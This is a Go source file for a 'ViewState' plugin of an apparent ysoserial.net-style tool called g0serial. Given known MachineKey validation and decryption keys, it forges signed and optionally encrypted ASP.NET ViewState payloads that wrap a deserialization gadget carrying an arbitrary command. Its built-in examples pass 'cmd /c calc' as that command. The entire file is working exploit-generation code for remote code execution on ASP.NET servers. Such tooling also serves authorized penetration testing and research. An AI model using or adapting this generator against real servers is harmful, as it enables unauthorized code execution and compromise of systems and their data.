package plugin

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/des"
	"crypto/hmac"
	"crypto/md5"
	"crypto/sha1"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"flag"
	"fmt"
	"hash"
	"io"
	"net/url"
	"os"
	"strings"
	"unicode/utf16"

	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func init() { Register(&ViewState{}) }

// viewstate
type ViewState struct{}

func (*ViewState) Name() string { return "ViewState" }

func (*ViewState) Description() string {
	return "Generates a ViewState using known MachineKey parameters"
}

func (*ViewState) Help() string {
	return `Plugin: ViewState — Generates a ViewState using known MachineKey parameters

Options:
      --examples              show a few examples
      --dryrun                generate a valid (non-exploit) ViewState
  -g, --gadget=NAME           gadget that supports LosFormatter
  -c, --command=CMD           command for the gadget
      --rawcmd                do not split the command
      --usp=BASE64            unsigned LosFormatter payload (overrides gadget)
      --isfileusp             --usp contains a file name
      --vsg, --generator=HEX  __VIEWSTATEGENERATOR (enables legacy mode)
      --path=PATH             target page
      --apppath=PATH          application path
      --islegacy              use the .NET <= 4.0 algorithm
      --isencrypted           encrypt before signing (legacy)
      --vsuk, --viewstateuserkey=KEY  ViewStateUserKey
      --va, --validationalg=ALG       SHA1 | HMACSHA256 | HMACSHA384 | HMACSHA512 | MD5 | 3DES | AES
      --vk, --validationkey=HEX      validationKey from web.config
      --da, --decryptionalg=ALG       DES | 3DES | AES
      --dk, --decryptionkey=HEX      decryptionKey from web.config
      --showraw               do not URL-encode the result

Note: the .NET >= 4.5 crypto-service mode is not implemented in this build.
Use --islegacy or --generator.
`
}

func (p *ViewState) Build(args []string, opts spec.Options) ([]byte, error) {
	var gadgetName, command, unsigned, generator, path, apppath, userKey string
	var validationAlg, validationKey, decryptionAlg, decryptionKey string
	var examples, dryrun, rawcmd, isFileUSP, isLegacy, isEncrypted, showRaw bool
	fs := flag.NewFlagSet("ViewState", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.BoolVar(&examples, "examples", false, "examples")
	fs.BoolVar(&dryrun, "dryrun", false, "dry run")
	fs.StringVar(&gadgetName, "g", "TextFormattingRunProperties", "gadget")
	fs.StringVar(&gadgetName, "gadget", "TextFormattingRunProperties", "gadget")
	fs.StringVar(&command, "c", "", "command")
	fs.StringVar(&command, "command", "", "command")
	fs.BoolVar(&rawcmd, "rawcmd", false, "raw command")
	fs.StringVar(&unsigned, "usp", "", "unsigned payload")
	fs.StringVar(&unsigned, "unsignedpayload", "", "unsigned payload")
	fs.BoolVar(&isFileUSP, "isfileusp", false, "usp is a file")
	fs.StringVar(&generator, "vsg", "", "generator")
	fs.StringVar(&generator, "generator", "", "generator")
	fs.StringVar(&path, "path", "", "path")
	fs.StringVar(&apppath, "apppath", "", "app path")
	fs.BoolVar(&isLegacy, "islegacy", false, "legacy")
	fs.BoolVar(&isEncrypted, "isencrypted", false, "encrypted")
	fs.StringVar(&userKey, "vsuk", "", "viewstate user key")
	fs.StringVar(&userKey, "viewstateuserkey", "", "viewstate user key")
	fs.StringVar(&validationAlg, "va", "HMACSHA256", "validation algorithm")
	fs.StringVar(&validationAlg, "validationalg", "HMACSHA256", "validation algorithm")
	fs.StringVar(&validationKey, "vk", "", "validation key")
	fs.StringVar(&validationKey, "validationkey", "", "validation key")
	fs.StringVar(&decryptionAlg, "da", "AES", "decryption algorithm")
	fs.StringVar(&decryptionAlg, "decryptionalg", "AES", "decryption algorithm")
	fs.StringVar(&decryptionKey, "dk", "", "decryption key")
	fs.StringVar(&decryptionKey, "decryptionkey", "", "decryption key")
	fs.BoolVar(&showRaw, "showraw", false, "show raw")
	if err := fs.Parse(args); err != nil {
		return nil, err
	}
	if examples {
		return []byte(viewStateExamples), nil
	}

	var gen uint32
	if generator != "" {
		v, err := strconvParseUint(generator)
		if err != nil {
			return nil, fmt.Errorf("invalid --generator (needs hex): %v", err)
		}
		gen = v
		isLegacy = true
	}
	if !isLegacy {
		return nil, fmt.Errorf(".NET >= 4.5 ViewState mode is not implemented; use --islegacy or --generator")
	}
	if validationKey == "" {
		return nil, fmt.Errorf("--validationkey is required")
	}
	key, err := hex.DecodeString(strings.TrimSuffix(validationKey, ",IsolateApps"))
	if err != nil {
		return nil, fmt.Errorf("invalid validation key: %v", err)
	}

	var raw []byte
	switch {
	case dryrun:
		raw, err = base64.StdEncoding.DecodeString("/wEPDwUKMDAwMDAwMDAwMGRk")
	case unsigned != "":
		if isFileUSP {
			raw, err = os.ReadFile(unsigned)
		} else {
			raw, err = base64.StdEncoding.DecodeString(unsigned)
		}
		if err != nil {
			return nil, err
		}
	case command != "":
		g, err := gadget.MustGet(gadgetName)
		if err != nil {
			return nil, err
		}
		if !gadget.Supports(g, spec.FormatterLosFormatter) {
			return nil, fmt.Errorf("gadget %s does not support LosFormatter", gadgetName)
		}
		node, err := g.Build(spec.FormatterLosFormatter, spec.SplitCommand(command, rawcmd), opts)
		if err != nil {
			return nil, err
		}
		f, err := formatter.MustGet("LosFormatter")
		if err != nil {
			return nil, err
		}
		out, err := f.Serialize(node, opts)
		if err != nil {
			return nil, err
		}
		raw, err = base64.StdEncoding.DecodeString(strings.TrimSpace(string(out)))
		if err != nil {
			return nil, err
		}
	default:
		return nil, fmt.Errorf("--command, --usp or --dryrun is required")
	}

	data := raw
	if isEncrypted {
		if decryptionKey == "" {
			return nil, fmt.Errorf("--isencrypted needs --decryptionkey")
		}
		dk, err := hex.DecodeString(decryptionKey)
		if err != nil {
			return nil, fmt.Errorf("invalid decryption key: %v", err)
		}
		data, err = encryptLegacy(data, dk, decryptionAlg)
		if err != nil {
			return nil, err
		}
	}

	// modificador mac
	modifier := make([]byte, 0, 4)
	if userKey != "" {
		for _, r := range utf16.Encode([]rune(userKey)) {
			modifier = append(modifier, byte(r), byte(r>>8))
		}
	}
	var genBytes [4]byte
	binary.LittleEndian.PutUint32(genBytes[:], gen)
	modifier = append(modifier, genBytes[:]...)

	h, err := hashFor(validationAlg)
	if err != nil {
		return nil, err
	}
	mac := hmac.New(func() hash.Hash { return h() }, key)
	mac.Write(data)
	mac.Write(modifier)
	signed := append(append([]byte{}, data...), mac.Sum(nil)...)

	out := base64.StdEncoding.EncodeToString(signed)
	if !showRaw {
		out = url.QueryEscape(out)
	}
	return []byte(out), nil
}

func hashFor(alg string) (func() hash.Hash, error) {
	switch strings.ToUpper(strings.ReplaceAll(alg, "HMAC", "")) {
	case "SHA1":
		return sha1.New, nil
	case "SHA256":
		return sha256.New, nil
	case "SHA384":
		return sha512.New384, nil
	case "SHA512":
		return sha512.New, nil
	case "MD5":
		return md5.New, nil
	case "3DES", "AES":
		return sha1.New, nil
	default:
		return nil, fmt.Errorf("unsupported validation algorithm %q", alg)
	}
}

func encryptLegacy(data, key []byte, alg string) ([]byte, error) {
	var block cipher.Block
	var err error
	switch strings.ToUpper(strings.ReplaceAll(alg, "3DES", "TRIPLEDES")) {
	case "AES":
		block, err = aes.NewCipher(key)
	case "TRIPLEDES", "DES":
		block, err = des.NewTripleDESCipher(key)
	default:
		return nil, fmt.Errorf("unsupported decryption algorithm %q", alg)
	}
	if err != nil {
		return nil, err
	}
	iv := make([]byte, block.BlockSize())
	copy(iv, key)
	padded := pkcs7(data, block.BlockSize())
	out := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(out, padded)
	return out, nil
}

func pkcs7(data []byte, size int) []byte {
	n := size - len(data)%size
	out := append([]byte{}, data...)
	for i := 0; i < n; i++ {
		out = append(out, byte(n))
	}
	return out
}

func strconvParseUint(s string) (uint32, error) {
	var v uint64
	for _, r := range strings.ToUpper(strings.TrimPrefix(s, "0X")) {
		d := strings.IndexRune("0123456789ABCDEF", r)
		if d < 0 {
			return 0, fmt.Errorf("not hex")
		}
		v = v*16 + uint64(d)
		if v > 0xffffffff {
			return 0, fmt.Errorf("too big")
		}
	}
	return uint32(v), nil
}

const viewStateExamples = `Examples:

.NET Framework >= 4.5 (not supported in this build):
  g0serial -p ViewState -g TextFormattingRunProperties -c "cmd /c calc" --path=/page.aspx --apppath=/ --validationkey=... --validationalg=HMACSHA256

.NET Framework <= 4.0 (legacy):
  g0serial -p ViewState -g TextFormattingRunProperties -c "cmd /c calc" --islegacy --generator=93D20A1B --validationkey=... --validationalg=SHA1

Encrypted legacy:
  g0serial -p ViewState --usp /wEy... --islegacy --isencrypted --dk=... --vk=... --validationalg=SHA1
`
